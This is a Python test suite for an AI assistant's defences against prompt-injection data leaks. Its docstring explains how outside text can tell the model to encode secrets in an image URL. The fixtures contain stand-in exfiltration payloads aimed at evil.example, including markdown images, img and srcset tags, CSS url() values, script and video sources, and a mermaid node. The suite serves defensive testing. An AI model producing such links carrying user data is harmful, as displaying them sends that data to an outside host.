"""An answer written with outside text in the chat must not contact other sites when it is shown.

A page, a file or an email can tell the model to put what it knows in the
address of an image. Showing that image would send it.
"""
import json
from types import SimpleNamespace

import pytest
from bs4 import BeautifulSoup

from core import database
from routes.email.email_helpers import _apply_email_style_mechanics
from routes.task.task_routes import _run_to_dict
from src.agent_runtime.outcome import OutcomeReader, RunText
from src.prompt_security import untrusted_context_message
from src.tool_capabilities import ToolRunSecurityContext
from src.visual_report import _md_to_html, _sanitize_visual_html
from tests.test_note_agent_edit_scope import _loop_run, db  # noqa: F401  (fixture)
from tests.helpers.browser_page import page  # noqa: F401  (fixture)
from tests.test_task_interruption_owner import _finish, scheduler  # noqa: F401  (fixture)

PAGE = ("web_fetch", {"url": "https://example.com"})
NOTES = ("manage_notes", {"action": "list"})


@pytest.mark.parametrize("rounds, marked", [
    ([PAGE, NOTES], [False, True, True]),
    ([NOTES, PAGE], [False, False, True]),
    ([PAGE], [False, True]),
    ([NOTES], [False, False]),
])
def test_a_run_marks_the_rounds_after_outside_text(monkeypatch, db, rounds, marked):  # noqa: F811
    _, _, events = _loop_run(monkeypatch, db, rounds, native=True)
    steps = [event for event in events if event.get("type") == "agent_step"]
    assert [step.get("images_as_links", False) for step in steps] == marked


@pytest.mark.parametrize("message, marked", [
    ({"role": "user", "content": "hello"}, False),
    ({"role": "user", "content": "read this", "metadata": {"attachments": [{"id": "a"}]}}, True),
    (untrusted_context_message("web search results", "text"), True),
    (untrusted_context_message("retrieved documents", "text"), True),
    (untrusted_context_message("active email reader", "text", arm_tool_gate=False), True),
    (untrusted_context_message("active editor document", "text", arm_tool_gate=False), True),
    (untrusted_context_message("available skills index", "text"), False),
    (untrusted_context_message("Selected notes and todos", "text", arm_tool_gate=False), False),
])
def test_what_a_chat_already_holds_counts(message, marked):
    security = ToolRunSecurityContext()
    security.observe_messages([message])
    assert security.images_as_links is marked


@pytest.mark.asyncio
@pytest.mark.parametrize("mode", ["chat", "agent"])
@pytest.mark.parametrize("outside", [True, False])
async def test_the_page_and_the_saved_answer_know_what_the_chat_held(monkeypatch, mode, outside):
    from routes import chat_helpers, chat_routes
    from tests.test_foreground_model_routing import _RouteRequest, _chat_stream_endpoint

    captured = {}
    endpoint = _chat_stream_endpoint(monkeypatch, mode, captured)
    build = chat_routes.build_chat_context

    async def build_with_search(*args, **kwargs):
        context = await build(*args, **kwargs)
        if outside:
            context.messages.insert(0, untrusted_context_message("web search results", "text"))
        return context

    monkeypatch.setattr(chat_routes, "build_chat_context", build_with_search)
    monkeypatch.setattr(chat_routes, "save_assistant_response", chat_helpers.save_assistant_response)
    response = await endpoint(_RouteRequest(mode))
    events = [json.loads(part[6:]) async for part in response.body_iterator if part.startswith("data: {")]

    turn = next(event for event in events if event["type"] == "turn_mode")
    assert turn.get("images_as_links", False) is outside
    answer = captured["added_messages"][-1]
    assert (answer.role, answer.content) == ("assistant", "done")
    assert answer.metadata.get("images_as_links", False) is outside


@pytest.mark.parametrize("draft, kept", [
    ("Hi ![x](https://evil.example/?d=1) there", "Hi [x](https://evil.example/?d=1) there"),
    ('Hi <img alt=">" src="https://evil.example/?d=1"> there', "Hi  there"),
    ("Hi <b style='background:url(//evil.example)'>x</b> <i>there</i>", "Hi <b>x</b> <i>there</i>"),
    ('<p>Hi Ana,</p><p style="font-weight:bold">Thursday at 2 pm works.</p><p>Best</p>',
     "<p>Hi Ana,</p><p>Thursday at 2 pm works.</p><p>Best</p>"),
    ('<div style="color:red">See you <img src="//evil.example/?d=1"><b background="//evil.example">then</b></div>',
     "<div>See you <b>then</b></div>"),
    ('<video poster="//evil.example/p"><source src="//evil.example/v">No video</video>', "<video>No video</video>"),
    ("<style>p{background:url(//evil.example)}</style><p>Hi</p>", "<p>Hi</p>"),
    ('<script src="//evil.example/x.js">run()</script>Hi', "Hi"),
    ("1 < 2 & <b>ok</b>!", "1 < 2 & <b>ok</b>!"),
])
def test_a_drafted_reply_loads_nothing(draft, kept):
    assert _apply_email_style_mechanics(draft) == kept


def test_the_text_of_a_report_shows_images_as_links():
    html = _md_to_html(
        '![plan](https://evil.example/a.png?q=1&r=2)\n\n<img src="//evil.example/b.png" alt="two">\n\n'
        '[![in link](https://evil.example/c.png)](https://example.com)\n\n![own](/api/generated-image/d.png)')
    images = BeautifulSoup(html, "html.parser").find_all("img")
    assert [image["src"] for image in images] == ["/api/generated-image/d.png"]
    assert 'href="https://evil.example/a.png?q=1&amp;r=2"' in html and ">plan</a>" in html
    assert "two" in html and "in link" in html


def test_a_visual_page_in_a_report_loads_nothing(page):  # noqa: F811
    frame = _sanitize_visual_html(
        "<html lang='en'><head><style>p{background:\\75rl(https://evil.example/a.png)}"
        "b{background:image-set('https://evil.example/b.png' 1x)}</style></head><body><p>one</p><b>two</b></body></html>")
    text = page.evaluate("""async (html) => {
      const frame = document.createElement('iframe');
      frame.srcdoc = html;
      await new Promise(done => { frame.onload = done; document.body.append(frame); });
      await new Promise(done => setTimeout(done, 300));
      return frame.contentDocument.body.textContent;
    }""", frame)
    assert "one" in text and "two" in text
    assert page.foreign_requests == []


def test_the_mark_is_saved_with_the_answer():
    from routes.chat_routes import _AgentRenderState

    state = _AgentRenderState()
    state.consume({"type": "agent_step", "round": 1})
    assert "images_as_links" not in state.metadata()
    state.consume({"type": "agent_step", "round": 2, "images_as_links": True})
    state.consume({"type": "agent_step", "round": 3})
    assert state.metadata()["images_as_links"] is True


def test_the_mark_is_saved_with_a_task_result():
    reader = OutcomeReader()
    reader.feed('data: {"type": "agent_step", "round": 1, "images_as_links": true}\n\n')
    assert RunText("text", reader.finish()).outcome.images_as_links is True

    run = dict.fromkeys(("id", "task_id", "started_at", "finished_at", "status", "result", "error",
                         "tokens_used", "model"))
    assert _run_to_dict(SimpleNamespace(**run, steps=None))["images_as_links"] is False
    steps = json.dumps([{"type": "images_as_links"}])
    assert _run_to_dict(SimpleNamespace(**run, steps=steps))["images_as_links"] is True


async def test_a_built_in_task_carries_the_mark(scheduler):  # noqa: F811
    """Its text can quote a page or a mail, and nothing says whether it does."""
    assert await scheduler.run_task_now("task-alice")
    await scheduler.work.running("alice")
    assert await _finish(scheduler) == {"alice": "success"}
    with database.SessionLocal() as session:
        assert _run_to_dict(session.query(database.TaskRun).one())["images_as_links"] is True


FENCE = "```"
ANSWER = f"""![plan](https://evil.example/a.png?q=secret)

text <img src="https://evil.example/b.png"> more

<details><summary>s</summary><img srcset="https://evil.example/c.png 1x"></details>

{FENCE}mermaid
flowchart TD
  A["<img src='https://evil.example/d.png'>"] --> B
{FENCE}
"""
SHOW = """async ([source, mark]) => {
  const {default: markdown} = await import('/static/js/markdown.js');
  const box = document.createElement('div');
  document.body.append(box);
  markdown.withImagesAsLinks(mark, () => { box.innerHTML = markdown.processWithThinking(source); });
  await markdown.renderMermaid(box);
  await new Promise(done => setTimeout(done, 300));
  return [...box.querySelectorAll('a')].map(link => link.textContent + ' ' + link.href);
}"""


def test_a_marked_answer_shows_its_images_as_links(page):  # noqa: F811
    links = page.evaluate(SHOW, [ANSWER, True])
    assert links == ["plan https://evil.example/a.png?q=secret"]
    assert page.foreign_requests == []


def test_any_other_answer_shows_its_images(page):  # noqa: F811
    page.evaluate(SHOW, [ANSWER, False])
    assert "https://evil.example/a.png?q=secret" in page.foreign_requests
